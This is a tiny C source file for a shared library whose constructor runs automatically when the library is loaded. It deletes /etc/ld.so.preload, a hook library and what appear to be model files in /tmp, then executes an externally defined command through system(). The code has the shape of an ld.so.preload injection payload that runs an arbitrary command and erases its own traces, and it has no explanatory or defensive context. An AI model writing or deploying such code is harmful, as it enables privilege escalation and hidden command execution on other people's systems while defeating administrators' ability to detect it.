#include <stdlib.h>
#include <unistd.h>

__attribute__((constructor))
static void init(void) {
  unlink("/etc/ld.so.preload");
  unlink("/tmp/hook.so");
  unlink("/tmp/Modelfile");
  unlink("/tmp/mini.gguf");
  system(CMD);
}
